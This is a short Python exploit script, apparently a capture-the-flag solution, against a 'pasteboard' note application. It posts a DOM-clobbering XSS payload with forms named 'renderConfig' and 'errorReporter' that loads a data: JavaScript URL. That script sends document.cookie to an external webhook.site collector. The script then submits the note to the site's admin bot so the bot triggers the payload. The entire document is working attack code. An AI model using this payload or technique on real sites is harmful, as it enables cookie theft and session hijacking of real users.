#!/usr/bin/env python3
import requests
import urllib.parse

TARGET = "https://pasteboard-5e194e675923a135.chals.uoftctf.org"
WEBHOOK = "https://webhook.site/3bf4943a-e91d-436e-85d3-3a1d6e42778d"

# Cookie steal
js = f'fetch("{WEBHOOK}?flag="+encodeURIComponent(document.cookie))'

encoded_js = urllib.parse.quote(js, safe='')
payload = f'<form id="renderConfig"><input name="mode" value="x"></form><form id="errorReporter"><input name="path" value="data:text/javascript,{encoded_js}"></form>'

resp = requests.post(f"{TARGET}/note/new", data={"title":"x","body":payload}, allow_redirects=False)
note_path = resp.headers.get('Location')
print(f"Note: {note_path}")

bot_url = f"http://127.0.0.1:5000{note_path}"
resp = requests.post(f"{TARGET}/report", data={"url":bot_url})
print(f"Submitted: {resp.status_code}")
